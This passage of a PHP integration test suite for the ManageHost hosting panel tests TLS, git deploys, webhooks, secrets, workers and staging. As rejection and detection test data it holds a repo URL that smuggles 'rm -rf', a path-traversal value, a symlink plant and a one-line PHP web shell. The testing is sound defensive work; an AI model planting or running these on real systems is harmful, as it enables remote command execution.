    \ManageHost\Core\Config::set(\ManageHost\Core\Config::merge($saved, ['paths' => ['db_tls' => "{$base}/ca", 'db_tls_mysql' => "{$base}/mysql"]]));
    try {
        $tls = new \ManageHost\Nodes\DbTls(new \ManageHost\Provisioning\System(), $root);
        assert_true(!$tls->serving(), 'not serving before setup');
        $names = \ManageHost\Nodes\DbTls::sans();
        assert_true(in_array('127.0.0.1', $names, true) && in_array('192.0.2.10', $names, true), 'the certificate names loopback and the server address');
        $r = $tls->ensure($names);
        assert_true($r['ca_created'] && $r['issued'], 'CA and certificate created');
        assert_true($tls->serving(), 'MySQL now serves it, without a restart');
        assert_same('0600', substr(sprintf('%o', fileperms("{$base}/ca/ca.key")), -4), 'CA key is root-only');
        $again = $tls->ensure($names);
        assert_true(!$again['ca_created'] && !$again['issued'], 'a second run changes nothing');
        $more = $tls->ensure([...$names, 'db.internal.test']);
        assert_true($more['issued'] && in_array('db.internal.test', $more['names'], true), 'a new address gets a new certificate from the same CA');
        assert_true(!$more['ca_created']);

        // New nodes: the bundle says to verify.
        $bundle = (new ReflectionMethod(\ManageHost\Nodes\NodeManager::class, 'bundle'))->invoke(new \ManageHost\Nodes\NodeManager(Itest::$db, $root), $root, 2, 'web2', '192.0.2.20', '', '127.0.0.1', 'x');
        $joined = \ManageHost\Nodes\NodeManager::configFromBundle($bundle, "{$base}/node-ca.pem", "{$base}/node.key");
        $nodeConfig = eval('?>' . $joined['config']);
        assert_true($nodeConfig['db']['ssl_verify'] === true, 'new nodes verify from the start');
        assert_same(\ManageHost\Nodes\DbTls::caPem(), $joined['ca'], 'and trust the platform CA');

        // Existing nodes: switched over only after a verified test connection.
        $password = 'node2-tls-' . bin2hex(random_bytes(4));
        (new \ManageHost\Nodes\NodeAccess($root, 'managehost_itest'))->apply(2, '127.0.0.1', $password);
        $config = "{$base}/node-config.php";
        $old = ['db' => ['host' => '127.0.0.1', 'port' => 3306, 'name' => 'managehost_itest_node_2', 'user' => 'mh_node_2', 'password' => $password, 'ssl_ca' => "{$base}/control-ca.pem", 'ssl_verify' => false], 'node' => ['server_id' => 2, 'role' => 'node']];
        file_put_contents($config, "<?php\nreturn " . var_export($old, true) . ";\n");
        file_put_contents("{$base}/control-ca.pem", (string) file_get_contents($before[0][0] === '/' ? $before[0] : '/var/lib/mysql/' . $before[0]));
        chmod($config, 0640);
        $system = new \ManageHost\Provisioning\System();
        exec('openssl req -x509 -newkey ec -pkeyopt ec_paramgen_curve:P-256 -nodes -keyout /dev/null -out ' . escapeshellarg("{$base}/wrong-ca.pem") . ' -days 1 -subj /CN=wrong 2>/dev/null');
        assert_throws(\ManageHost\Provisioning\ProvisioningException::class, fn () => \ManageHost\Nodes\DbTls::enableOnNode($system, (string) file_get_contents("{$base}/wrong-ca.pem"), $config), 'a CA that did not sign the certificate fails the test connection');
        assert_same($old, require $config, 'and nothing was changed');
        assert_true(!is_file("{$base}/control-ca.pem.new"), 'the staged CA is removed');
        assert_throws(\ManageHost\Provisioning\ProvisioningException::class, fn () => \ManageHost\Nodes\DbTls::enableOnNode($system, 'not a certificate', $config));

        $msg = \ManageHost\Nodes\DbTls::enableOnNode($system, (string) \ManageHost\Nodes\DbTls::caPem(), $config);
        assert_true(str_contains($msg, 'now verifying'), $msg);
        $new = require $config;
        assert_true($new['db']['ssl_verify'] === true, 'the node verifies from now on');
        assert_same(\ManageHost\Nodes\DbTls::caPem(), file_get_contents("{$base}/control-ca.pem"), 'with the platform CA');
        assert_same($old, require "{$config}.before-db-tls", 'the old config is kept');
        assert_same('0640', substr(sprintf('%o', fileperms($config)), -4), 'permissions kept');
        $verified = \ManageHost\Core\Database::connect('127.0.0.1', 3306, 'managehost_itest_node_2', 'mh_node_2', $password, null, ['ssl_ca' => "{$base}/control-ca.pem", 'ssl_verify' => true]);
        assert_same(1, (int) $verified->scalar('SELECT 1'), 'a verified connection works');
        assert_true(str_contains(\ManageHost\Nodes\DbTls::enableOnNode($system, (string) \ManageHost\Nodes\DbTls::caPem(), $config), 'already'), 'running it again is harmless');

        // The node reports it in its host checks; the checkup reads them.
        \ManageHost\Core\Config::set(\ManageHost\Core\Config::merge(\ManageHost\Core\Config::all(), ['node' => ['role' => 'node']]));
        assert_same('yes', (new \ManageHost\Security\HostChecks(new AptTestSystem()))->collect()['db_tls']);
    } finally {
        \ManageHost\Core\Config::set($saved);
        foreach (['ssl_ca' => $before[0], 'ssl_cert' => $before[1], 'ssl_key' => $before[2]] as $var => $value) {
            $root->exec("SET GLOBAL {$var} = " . $root->quote((string) $value));
            $root->exec("RESET PERSIST IF EXISTS {$var}");
        }
        $root->exec('ALTER INSTANCE RELOAD TLS');
        exec('rm -rf ' . escapeshellarg($base));
    }
});

test('integration: git deploys build atomic releases, keep shared paths, refuse broken builds and roll back instantly', function () {
    $db = Itest::$db;
    $deploys = new \ManageHost\Services\DeployService($db, Itest::$queue);
    $id = Itest::sites()->create(Itest::$bob, 'bob-app.test', Itest::$php, false, (int) Itest::$admin['id']);
    Itest::work();
    $site = $db->first('SELECT * FROM sites WHERE id = ?', [$id]);
    assert_same('active', $site['status']);
    $home = '/srv/mh-test/sites/' . $site['system_user'];

    $v1 = itest_repo_commit('First release', [
        'public/index.php' => "<?php echo 'v1';\n",
        'storage/.gitkeep' => '',
        'REVISION' => 'from the repo',
    ]);
    assert_throws(\ManageHost\Core\ValidationException::class, fn () => $deploys->configure($site, ['deploy_repo' => 'https://example.com/x;rm -rf', 'deploy_branch' => 'main']));
    assert_throws(\ManageHost\Core\ValidationException::class, fn () => $deploys->configure($site, ['deploy_repo' => 'file:///srv/mh-test/repo.git', 'shared_paths' => '../etc']));
    $deploys->configure($site, [
        'deploy_repo' => 'file:///srv/mh-test/repo.git',
        'deploy_branch' => 'main',
        'docroot' => 'public',
        'build_commands' => "echo \"built \$MH_RELEASE\" > public/build.txt\nphp -r 'echo \"php \", PHP_MAJOR_VERSION, \".\", PHP_MINOR_VERSION, PHP_EOL;'\nid -un",
        'release_commands' => 'echo migrated >> ../../shared/storage/migrations.log',
        'shared_paths' => "storage\npublic/uploads",
        'keep_releases' => '2',
    ]);
    $site = $db->first('SELECT * FROM sites WHERE id = ?', [$id]);
    assert_true(str_starts_with($site['deploy_key_public'], 'ssh-ed25519 '), 'deploy key generated');
    assert_true(!str_contains($site['deploy_key_sealed'], 'PRIVATE KEY'), 'private key stored sealed');
    assert_same(48, strlen($site['webhook_secret']));

    // First deploy.
    $d1 = $deploys->deploy($site, (int) Itest::$admin['id']);
    assert_throws(\ManageHost\Core\ValidationException::class, fn () => $deploys->deploy($site, null), 'one deployment at a time');
    Itest::work();
    $dep = $db->first('SELECT * FROM deployments WHERE id = ?', [$d1]);
    assert_same('active', $dep['status'], (string) $dep['error'] . ' ' . $db->scalar('SELECT log FROM deployment_nodes WHERE deployment_id = ?', [$d1]));
    assert_same($v1, $dep['commit_sha']);
    assert_same('First release', $dep['commit_message']);
    $r1 = $dep['release_id'];
    assert_same("releases/{$r1}", readlink("{$home}/current"));
    assert_same($r1, $db->scalar('SELECT current_release FROM sites WHERE id = ?', [$id]));
    assert_same("built {$r1}\n", file_get_contents("{$home}/current/public/build.txt"));
    assert_same("{$v1}\n", file_get_contents("{$home}/current/REVISION"), 'REVISION written by the platform, not the repo');
    assert_true(!is_dir("{$home}/current/.git"), 'no .git in releases');
    assert_same($site['system_user'], posix_getpwuid(fileowner("{$home}/current/public/build.txt"))['name'], 'built as the site user');
    $nodeLog = (string) $db->scalar('SELECT log FROM deployment_nodes WHERE deployment_id = ?', [$d1]);
    assert_true(str_contains($nodeLog, 'php ' . Itest::$php) && str_contains($nodeLog, $site['system_user']), $nodeLog);
    assert_same('../../shared/storage', readlink("{$home}/current/storage"));
    assert_same('../../../shared/public/uploads', readlink("{$home}/current/public/uploads"));
    assert_same("migrated\n", file_get_contents("{$home}/shared/storage/migrations.log"));
    $vhost = file_get_contents('/etc/nginx/managehost/sites/bob-app.test.conf');
    assert_true(str_contains($vhost, "root  {$home}/current/public;"), 'document root moved into the release');
    exec('nginx -t 2>&1', $out, $code);
    assert_same(0, $code, implode("\n", $out));

    // Second deploy keeps shared data.
    file_put_contents("{$home}/shared/storage/user-upload.txt", 'keep me');
    $v2 = itest_repo_commit('Second release', ['public/index.php' => "<?php echo 'v2';\n"]);
    $d2 = $deploys->deploy($site, null);
    Itest::work();
    $r2 = $db->scalar('SELECT release_id FROM deployments WHERE id = ?', [$d2]);
    assert_same('active', $db->scalar('SELECT status FROM deployments WHERE id = ?', [$d2]));
    assert_same('superseded', $db->scalar('SELECT status FROM deployments WHERE id = ?', [$d1]));
    assert_same("<?php echo 'v2';\n", file_get_contents("{$home}/current/public/index.php"));
    assert_same('keep me', file_get_contents("{$home}/current/storage/user-upload.txt"));
    assert_same("migrated\nmigrated\n", file_get_contents("{$home}/shared/storage/migrations.log"), 'release commands ran once per deploy');

    // A broken build never goes live.
    $db->update('sites', ['build_commands' => "echo compiling\nexit 3"], 'id = ?', [$id]);
    itest_repo_commit('Broken release', ['public/index.php' => "<?php echo 'v3';\n"]);
    $d3 = $deploys->deploy($db->first('SELECT * FROM sites WHERE id = ?', [$id]), null);
    Itest::work();
    $dep = $db->first('SELECT * FROM deployments WHERE id = ?', [$d3]);
    assert_same('failed', $dep['status']);
    assert_true(str_contains((string) $dep['error'], 'exit 3'), (string) $dep['error']);
    assert_same("releases/{$r2}", readlink("{$home}/current"), 'still on the previous release');
    assert_true(!is_dir("{$home}/releases/{$dep['release_id']}"), 'broken release removed');
    assert_true(str_contains((string) $db->scalar('SELECT log FROM deployment_nodes WHERE deployment_id = ?', [$d3]), 'compiling'));
    $db->update('sites', ['build_commands' => null], 'id = ?', [$id]);

    // Instant rollback.
    $site = $db->first('SELECT * FROM sites WHERE id = ?', [$id]);
    assert_same([$r2, $r1], $deploys->availableReleases($site));
    $rb = $deploys->rollback($site, $d1, (int) Itest::$admin['id']);
    $job = Itest::work();
    assert_same('done', $job['status'], $job['log']);
    assert_same('active', $db->scalar('SELECT status FROM deployments WHERE id = ?', [$rb]));
    assert_same("releases/{$r1}", readlink("{$home}/current"));
    assert_same($r1, $db->scalar('SELECT current_release FROM sites WHERE id = ?', [$id]));
    assert_throws(\ManageHost\Core\ValidationException::class, fn () => $deploys->rollback($db->first('SELECT * FROM sites WHERE id = ?', [$id]), $d1, null), 'already live');

    // keep_releases = 2 prunes older releases (the live one is always kept).
    $deploys->deploy($db->first('SELECT * FROM sites WHERE id = ?', [$id]), null);
    Itest::work();
    $onDisk = \ManageHost\Provisioning\Releases::onDisk($home);
    assert_same(2, count($onDisk), implode(',', $onDisk));

    // Push webhooks.
    $site = $db->first('SELECT * FROM sites WHERE id = ?', [$id]);
    $v4 = itest_repo_commit('Pushed', ['public/index.php' => "<?php echo 'v4';\n"]);
    $body = json_encode(['ref' => 'refs/heads/main', 'after' => $v4]);
    $sig = 'sha256=' . hash_hmac('sha256', $body, $site['webhook_secret']);
    assert_same(401, $deploys->webhook($id, ['x-hub-signature-256' => 'sha256=00', 'x-github-event' => 'push'], $body)[0]);
    assert_same([200, 'pong'], $deploys->webhook($id, ['x-hub-signature-256' => 'sha256=' . hash_hmac('sha256', '{}', $site['webhook_secret']), 'x-github-event' => 'ping'], '{}'));
    $other = json_encode(['ref' => 'refs/heads/feature', 'after' => $v4]);
    assert_same(202, $deploys->webhook($id, ['x-hub-signature-256' => 'sha256=' . hash_hmac('sha256', $other, $site['webhook_secret']), 'x-github-event' => 'push'], $other)[0]);
    assert_same(0, (int) $db->scalar("SELECT COUNT(*) FROM deployments WHERE trigger_type = 'webhook'"), 'other branches ignored');
    [$status] = $deploys->webhook($id, ['x-hub-signature-256' => $sig, 'x-github-event' => 'push'], $body);
    assert_same(202, $status);
    Itest::work();
    $dep = $db->first("SELECT * FROM deployments WHERE trigger_type = 'webhook'");
    assert_same(['active', $v4], [$dep['status'], $dep['commit_sha']], (string) $dep['error']);
    assert_same("<?php echo 'v4';\n", file_get_contents("{$home}/current/public/index.php"));
    $gitlab = json_encode(['ref' => 'refs/heads/main', 'after' => str_repeat('a', 40)]);
    assert_same(202, $deploys->webhook($id, ['x-gitlab-token' => $site['webhook_secret'], 'x-gitlab-event' => 'Push Hook'], $gitlab)[0]);
    Itest::work();
    assert_true(str_contains((string) $db->scalar("SELECT error FROM deployments WHERE trigger_type = 'webhook' ORDER BY id DESC LIMIT 1"), 'not found'), 'unknown commits are refused');
    // Code checks: each deploy is checked; a syntax error stops it before any command runs.
    assert_same('passed', $db->scalar('SELECT status FROM code_checks WHERE deployment_id = ?', [$d2]), 'clean commit passes');
    $before = readlink("{$home}/current");
    $db->update('sites', ['release_commands' => "echo ran >> ../../shared/storage/blocked.log"], 'id = ?', [$id]);
    itest_repo_commit('Typo', ['public/typo.php' => "<?php
function ( {
"]);
    $d4 = $deploys->deploy($db->first('SELECT * FROM sites WHERE id = ?', [$id]), null);
    Itest::work();
    $dep = $db->first('SELECT * FROM deployments WHERE id = ?', [$d4]);
    assert_same('failed', $dep['status']);
    assert_true(str_contains((string) $dep['error'], 'public/typo.php:2'), (string) $dep['error']);
    assert_true(!is_file("{$home}/shared/storage/blocked.log"), 'release commands never ran');
    $check = $db->first('SELECT * FROM code_checks WHERE deployment_id = ?', [$d4]);
    assert_true($check['status'] === 'failed' && (int) $check['blocked'] === 1, json_encode($check));
    assert_same($before, readlink("{$home}/current"));
    // In "warn" mode the same commit deploys, with the problem reported.
    $db->update('sites', ['code_checks' => 'warn', 'release_commands' => "echo migrated >> ../../shared/storage/migrations.log"], 'id = ?', [$id]);
    $d5 = $deploys->deploy($db->first('SELECT * FROM sites WHERE id = ?', [$id]), null);
    Itest::work();
    assert_same('active', $db->scalar('SELECT status FROM deployments WHERE id = ?', [$d5]));
    assert_same(0, (int) $db->scalar('SELECT blocked FROM code_checks WHERE deployment_id = ?', [$d5]));
    itest_repo_commit('Fix typo', ['public/typo.php' => "<?php
"]);
    $db->update('sites', ['code_checks' => 'block'], 'id = ?', [$id]);
    $d6 = $deploys->deploy($db->first('SELECT * FROM sites WHERE id = ?', [$id]), null);
    Itest::work();
    assert_same('active', $db->scalar('SELECT status FROM deployments WHERE id = ?', [$d6]));

    // Live code: a file dropped into the release is found; accepting makes it the reference.
    $drift = new \ManageHost\Security\CodeDrift($db);
    $siteRow = $db->first('SELECT * FROM sites WHERE id = ?', [$id]);
    assert_same('clean', $drift->check($siteRow, 1, $home)['status']);
    file_put_contents("{$home}/current/public/x.php", '<?php system($_GET["c"]);');
    $row = $drift->check($siteRow, 1, $home);
    assert_same(['changed', 1], [$row['status'], $row['php_changes']]);
    assert_same('clean', $drift->check($siteRow, 1, $home, true)['status']);
    unlink("{$home}/current/public/x.php");
    $drift->check($siteRow, 1, $home, true);

});

test('integration: a multi-server deploy goes live only when every server has built it', function () {
    $db = Itest::$db;
    $deploys = new \ManageHost\Services\DeployService($db, Itest::$queue);
    $site = $db->first("SELECT * FROM sites WHERE domain = 'bob-ha.test'");
    $deploys->configure($site, ['deploy_repo' => 'file:///srv/mh-test/repo.git', 'deploy_branch' => 'main', 'docroot' => 'public', 'keep_releases' => '3']);
    $site = $db->first('SELECT * FROM sites WHERE id = ?', [$site['id']]);
    $d = $deploys->deploy($site, null);
    Itest::work(); // control resolves, server 1 builds; server 2's build waits
    assert_same('built', $db->scalar('SELECT status FROM deployment_nodes WHERE deployment_id = ? AND server_id = 1', [$d]));
    $job = $db->first("SELECT * FROM jobs WHERE type = 'release.build' AND server_id = 2 AND status = 'queued'");
    assert_true($job !== null, 'server 2 has its own build job');
    $payload = json_decode($job['payload'], true);
    assert_true(!str_contains($payload['deploy_key'], 'PRIVATE KEY'), 'no plaintext key in the payload');
    $opened = \ManageHost\Nodes\Sealer::open($payload['deploy_key'], \ManageHost\Nodes\Sealer::loadKeypair('/srv/mh-test/keys/node2.key'));
    assert_true(str_contains($opened, 'BEGIN OPENSSH PRIVATE KEY'), 'sealed to server 2 only');
    assert_same(false, $payload['run_release_commands'], 'release commands run on one server only');
    assert_same(null, $db->scalar('SELECT current_release FROM sites WHERE id = ?', [$site['id']]));

    // Server 2 fails its build: nothing switches anywhere and server 1's release is cleaned up.
    Itest::$queue->fail((int) $job['id'], 'disk full', false);
    $db->update('deployment_nodes', ['status' => 'failed', 'log' => "disk full\n"], 'deployment_id = ? AND server_id = 2', [$d]);
    Itest::work();
    $dep = $db->first('SELECT * FROM deployments WHERE id = ?', [$d]);
    assert_same('failed', $dep['status']);
    assert_true(str_contains((string) $dep['error'], 'web2: disk full'), (string) $dep['error']);
    assert_same(0, (int) $db->scalar("SELECT COUNT(*) FROM jobs WHERE type = 'release.activate' AND site_id = ?", [$site['id']]), 'never activated');
    $home = '/srv/mh-test/sites/' . $site['system_user'];
    assert_true(!is_dir("{$home}/releases/{$dep['release_id']}"), 'built release discarded on server 1');
    assert_true(!is_link("{$home}/current"), 'site still serves its original files');
});

function itest_supervisor(string $pattern): string
{
    return (string) shell_exec('supervisorctl status ' . escapeshellarg($pattern) . ' 2>&1');
}

test('integration: environment variables and secrets reach shared/.env as the site user, never readable from the panel', function () {
    $db = Itest::$db;
    $env = new \ManageHost\Services\EnvironmentService($db, Itest::$queue);
    $site = $db->first("SELECT * FROM sites WHERE domain = 'bob-app.test'");
    $home = '/srv/mh-test/sites/' . $site['system_user'];
    $env->set($site, 'app_name', 'Bob\'s "App"', false, null);
    $env->set($site, 'APP_KEY', 'base64:c2VjcmV0LWtleS0xMjM=', true, null);
    $env->set($site, 'PRICE', 'costs $5', false, null);
    assert_same(1, (int) $db->scalar("SELECT COUNT(*) FROM jobs WHERE site_id = ? AND type = 'site.env_sync' AND status = 'queued'", [$site['id']]), 'publishes are coalesced');
    assert_throws(\ManageHost\Core\ValidationException::class, fn () => $env->set($site, 'REDIS_HOST', 'x', false, null));
    assert_throws(\ManageHost\Core\ValidationException::class, fn () => $env->set($site, '1BAD', 'x', false, null));
    $stored = $db->first("SELECT * FROM site_env WHERE site_id = ? AND name = 'APP_KEY'", [$site['id']]);
    assert_same(null, $stored['value']);
    assert_true(!str_contains((string) $stored['sealed'], 'c2VjcmV0'), 'secret sealed in the database');
    assert_throws(\RuntimeException::class, fn () => \ManageHost\Nodes\Sealer::open((string) $stored['sealed'], sodium_crypto_box_keypair()), 'only the vault key opens it');

    $job = Itest::work();
    assert_same('done', $job['status'], $job['log']);
    $file = (string) file_get_contents("{$home}/shared/.env");
    assert_true(str_contains($file, 'APP_NAME="Bob\'s \\"App\\""'), $file);
    assert_true(str_contains($file, 'APP_KEY="base64:c2VjcmV0LWtleS0xMjM="'), $file);
    assert_true(str_contains($file, 'PRICE="costs \\$5"'), $file);
    assert_same($site['system_user'], posix_getpwuid(fileowner("{$home}/shared/.env"))['name']);
    assert_same('0600', substr(sprintf('%o', fileperms("{$home}/shared/.env")), -4));
    assert_same('../../shared/.env', readlink("{$home}/current/.env"), 'linked into the live release');
    assert_true(!str_contains((string) $db->scalar("SELECT payload FROM jobs WHERE type = 'site.write_env' ORDER BY id DESC LIMIT 1"), 'c2VjcmV0'), 'payload scrubbed');

    // A planted symlink can't make root write elsewhere.
    unlink("{$home}/shared/.env");
    symlink('/etc/managehost-should-not-exist', "{$home}/shared/.env");
    $env->set($site, 'LOG_LEVEL', 'info', false, null);
    Itest::work();
    assert_true(!file_exists('/etc/managehost-should-not-exist'), 'root did not follow the link');
    assert_true(is_file("{$home}/shared/.env") && !is_link("{$home}/shared/.env"));

    $count = $env->import($site, "# comment\nexport MAIL_PASSWORD='p@ss word'\nAPP_DEBUG=false # inline\nQUOTED=\"line\\nbreak\"\n", null);
    assert_same(3, $count);
    assert_same('1', (string) $db->scalar("SELECT is_secret FROM site_env WHERE site_id = ? AND name = 'MAIL_PASSWORD'", [$site['id']]));
    assert_same('false', $db->scalar("SELECT value FROM site_env WHERE site_id = ? AND name = 'APP_DEBUG'", [$site['id']]));
    Itest::work();
    assert_true(str_contains((string) file_get_contents("{$home}/shared/.env"), 'MAIL_PASSWORD="p@ss word"'));
});

test('integration: variables are edited in place; secrets keep their value unless retyped; one invalid row saves nothing', function () {
    $db = Itest::$db;
    $env = new \ManageHost\Services\EnvironmentService($db, Itest::$queue);
    $site = $db->first("SELECT * FROM sites WHERE domain = 'bob-app.test'");
    $home = '/srv/mh-test/sites/' . $site['system_user'];
    $id = static fn (string $n) => (int) $db->scalar('SELECT id FROM site_env WHERE site_id = ? AND name = ?', [$site['id'], $n]);
    $sealedBefore = (string) $db->scalar('SELECT sealed FROM site_env WHERE id = ?', [$id('APP_KEY')]);

    // Invalid row: nothing changes.
    $e = assert_throws(\ManageHost\Core\ValidationException::class, fn () => $env->update($site, [
        $id('LOG_LEVEL') => ['name' => 'LOG_LEVEL', 'value' => 'debug'],
        $id('PRICE') => ['name' => 'APP_DEBUG', 'value' => 'x'],
    ], null));
    assert_true(str_contains(implode(' ', $e->errors), 'APP_DEBUG already exists'), implode(' ', $e->errors));
    assert_same('info', $db->scalar('SELECT value FROM site_env WHERE id = ?', [$id('LOG_LEVEL')]));
    // A secret can't become plain without its value.
    assert_throws(\ManageHost\Core\ValidationException::class, fn () => $env->update($site, [$id('APP_KEY') => ['name' => 'APP_KEY', 'value' => '']], null));

    $count = $env->update($site, [
        $id('LOG_LEVEL') => ['name' => 'LOG_LEVEL', 'value' => 'debug'],                  // value edited
        $id('PRICE') => ['name' => 'item_price', 'value' => 'costs $5'],                   // renamed
        $id('APP_KEY') => ['name' => 'APP_KEY', 'value' => '', 'secret' => '1'],            // secret kept
        $id('APP_DEBUG') => ['name' => 'APP_DEBUG', 'value' => 'false', 'secret' => '1'],   // made secret
        $id('QUOTED') => ['name' => 'QUOTED', 'remove' => '1'],                             // removed
        $id('APP_NAME') => ['name' => 'APP_NAME', 'value' => 'Bob\'s "App"'],              // unchanged
    ], null);
    assert_same(4, $count, 'the kept secret and the unchanged row are not writes');
    assert_same('debug', $db->scalar('SELECT value FROM site_env WHERE id = ?', [$id('LOG_LEVEL')]));
    assert_true($id('ITEM_PRICE') > 0 && $id('PRICE') === 0, 'renamed, in capitals');
    assert_same($sealedBefore, (string) $db->scalar('SELECT sealed FROM site_env WHERE id = ?', [$id('APP_KEY')]), 'empty box keeps the secret');
    $debug = $db->first('SELECT value, is_secret, sealed FROM site_env WHERE id = ?', [$id('APP_DEBUG')]);
    assert_same(1, (int) $debug['is_secret']);
    assert_same(null, $debug['value']);
    assert_same(0, $id('QUOTED'));
    assert_same(0, $env->update($site, [$id('APP_NAME') => ['name' => 'APP_NAME', 'value' => 'Bob\'s "App"']], null), 'nothing changed');

    $job = Itest::work();
    assert_same('done', $job['status'], $job['log']);
    $file = (string) file_get_contents("{$home}/shared/.env");
    foreach (['LOG_LEVEL="debug"', 'ITEM_PRICE="costs \\$5"', 'APP_KEY="base64:c2VjcmV0LWtleS0xMjM="', 'APP_DEBUG="false"'] as $line) {
        assert_true(str_contains($file, $line), "{$line} in {$file}");
    }
    assert_true(!preg_match('/^PRICE=/m', $file) && !str_contains($file, 'QUOTED='), $file);
});

test('integration: Supervisor workers, a private Redis and the scheduler', function () {
    $db = Itest::$db;
    $app = new \ManageHost\Services\AppConfigService($db, Itest::$queue);
    $site = $db->first("SELECT * FROM sites WHERE domain = 'bob-app.test'");
    $user = $site['system_user'];
    $home = "/srv/mh-test/sites/{$user}";

    $app->saveWorker($site, 'default', 'php -r \'while (true) { echo getenv("HOME"), " ", PHP_VERSION, " 100%\\n"; sleep(2); }\'', 2, null);
    assert_throws(\ManageHost\Core\ValidationException::class, fn () => $app->saveWorker($site, 'Bad Name', 'x', 1, null));
    $app->setScheduler($site, 'php -r \'echo date("H:i"), " 50%\\n";\'', null);
    $app->setRedis($site, true, 64, null);
    assert_same(1, (int) $db->scalar("SELECT COUNT(*) FROM jobs WHERE site_id = ? AND type = 'site.app_sync' AND status = 'queued'", [$site['id']]), 'changes coalesce into one apply');
    Itest::work();

    $conf = (string) file_get_contents("/etc/supervisor/conf.d/managehost-{$user}.conf");
    assert_true(str_contains($conf, "[program:{$user}-w-default]") && str_contains($conf, 'numprocs=2') && str_contains($conf, "user={$user}"), $conf);
    assert_true(str_contains($conf, '100%%'), 'supervisor % expansion escaped');
    assert_true(str_contains($conf, "directory={$home}/current"));
    usleep(2_500_000);
    $status = itest_supervisor("{$user}-workers:*");
    assert_same(2, substr_count($status, 'RUNNING'), $status);
    assert_true(str_contains((string) @file_get_contents("{$home}/logs/worker-default.log"), "{$home}/tmp " . PHP_MAJOR_VERSION), 'worker runs as the site with its PHP');

    // Redis: password required, connection details published.
    $port = 20000 + (int) $site['id'];
    assert_true(str_contains(itest_supervisor("{$user}-redis"), 'RUNNING'), itest_supervisor("{$user}-redis"));
    $redisConf = (string) file_get_contents("/etc/managehost-redis/{$user}.conf");
    assert_true(str_contains($redisConf, 'bind 127.0.0.1') && str_contains($redisConf, 'maxmemory 64mb') && str_contains($redisConf, 'rename-command CONFIG ""'), $redisConf);
    preg_match('/requirepass (\w+)/', $redisConf, $m);
    assert_same('NOAUTH', substr(trim((string) shell_exec("redis-cli -p {$port} PING 2>&1")), 0, 6));
    assert_same('PONG', trim((string) shell_exec("redis-cli -p {$port} --no-auth-warning -a {$m[1]} PING 2>&1")));
    $redisUser = trim((string) shell_exec("ps -o user= -C redis-server | sort -u | grep {$user}"));
    assert_same($user, $redisUser, 'redis runs as the site user');
    $file = (string) file_get_contents("{$home}/shared/.env");
    assert_true(str_contains($file, 'REDIS_HOST="127.0.0.1"') && str_contains($file, "REDIS_PORT=\"{$port}\"") && str_contains($file, "REDIS_PASSWORD=\"{$m[1]}\""), $file);
    assert_same('1', (string) $db->scalar("SELECT is_secret FROM site_env WHERE site_id = ? AND name = 'REDIS_PASSWORD'", [$site['id']]));

    // Scheduler: one cron line as the site user, % escaped for cron.
    $cron = (string) file_get_contents(\ManageHost\Provisioning\Paths::cronFile($user));
    assert_true(str_contains($cron, "* * * * * {$user} ") && str_contains($cron, '50\%') && str_contains($cron, "{$home}/logs/scheduler.log"), $cron);
    preg_match('/^\* \* \* \* \* \S+ (.*)$/m', $cron, $line);
    exec('runuser -u ' . $user . ' -- /bin/sh -c ' . escapeshellarg(str_replace('\%', '%', $line[1])), $o, $code);
    assert_same(0, $code);
    assert_true(str_contains((string) file_get_contents("{$home}/logs/scheduler.log"), '50%'), 'scheduler command runs');
    // ...and records when it ran and how it ended, for the background jobs check.
    [$ranAt, $exit] = \ManageHost\Provisioning\AppHealth::schedulerState("{$home}/logs/scheduler.state");
    assert_same(0, $exit, (string) @file_get_contents("{$home}/logs/scheduler.state"));
    assert_true($ranAt !== null && abs(strtotime("{$ranAt} UTC") - time()) < 60, (string) $ranAt);

    // A deploy restarts the workers gracefully.
    $before = itest_supervisor("{$user}-workers:*");
    (new \ManageHost\Services\DeployService($db, Itest::$queue))->deploy($db->first('SELECT * FROM sites WHERE id = ?', [$site['id']]), null);
    Itest::work();
    $activate = (string) $db->scalar("SELECT log FROM jobs WHERE type = 'release.activate' AND site_id = ? ORDER BY id DESC LIMIT 1", [$site['id']]);
    assert_true(str_contains($activate, "supervisorctl restart '{$user}-workers:*'"), $activate);
    usleep(1_500_000);
    assert_same(2, substr_count(itest_supervisor("{$user}-workers:*"), 'RUNNING'));
    assert_true(itest_supervisor("{$user}-workers:*") !== $before, 'new worker processes');

    // Suspending stops workers and the scheduler; restoring brings them back. Redis keeps its data.
    Itest::sites()->queue($db->first('SELECT * FROM sites WHERE id = ?', [$site['id']]), 'site.suspend', 1);
    Itest::work();
    assert_true(!str_contains((string) file_get_contents("/etc/supervisor/conf.d/managehost-{$user}.conf"), '-w-default'), 'workers removed while suspended');
    assert_true(!is_file(\ManageHost\Provisioning\Paths::cronFile($user)), 'scheduler off while suspended');
    assert_true(str_contains(itest_supervisor("{$user}-redis"), 'RUNNING'));
    Itest::sites()->queue($db->first('SELECT * FROM sites WHERE id = ?', [$site['id']]), 'site.unsuspend', 1);
    Itest::work();
    usleep(1_500_000);
    assert_same(2, substr_count(itest_supervisor("{$user}-workers:*"), 'RUNNING'));
    assert_true(is_file(\ManageHost\Provisioning\Paths::cronFile($user)));
});

test('integration: staging copies settings, variables and workers behind a password, kept out of search engines', function () {
    $db = Itest::$db;
    $env = new \ManageHost\Services\EnvironmentService($db, Itest::$queue);
    $parent = $db->first("SELECT * FROM sites WHERE domain = 'bob-app.test'");
    $result = $env->createStaging($parent, 'staging', 'develop', (int) Itest::$admin['id']);
    assert_throws(\ManageHost\Core\ValidationException::class, fn () => $env->createStaging($db->first('SELECT * FROM sites WHERE id = ?', [$result['site_id']]), 'x', 'y', 1), 'no staging of staging');
    $job = Itest::work();
    $site = $db->first('SELECT * FROM sites WHERE id = ?', [$result['site_id']]);
    assert_same(['staging.bob-app.test', 'active', 'staging', 'develop'], [$site['domain'], $site['status'], $site['environment'], $site['deploy_branch']], (string) $job['log']);
    assert_same((int) $parent['id'], (int) $site['parent_site_id']);
    assert_same($parent['deploy_key_sealed'], $site['deploy_key_sealed'], 'same read-only deploy key');
    assert_true($site['webhook_secret'] !== $parent['webhook_secret'], 'own webhook secret');
    assert_same(
        $db->scalar("SELECT sealed FROM site_env WHERE site_id = ? AND name = 'APP_KEY'", [$parent['id']]),
        $db->scalar("SELECT sealed FROM site_env WHERE site_id = ? AND name = 'APP_KEY'", [$site['id']]),
        'secrets copied still sealed',
    );
    assert_same(0, (int) $db->scalar("SELECT COUNT(*) FROM site_env WHERE site_id = ? AND name LIKE 'REDIS%' AND managed = 0", [$site['id']]), 'platform-managed values are not copied');

    $vhost = (string) file_get_contents('/etc/nginx/managehost/sites/staging.bob-app.test.conf');
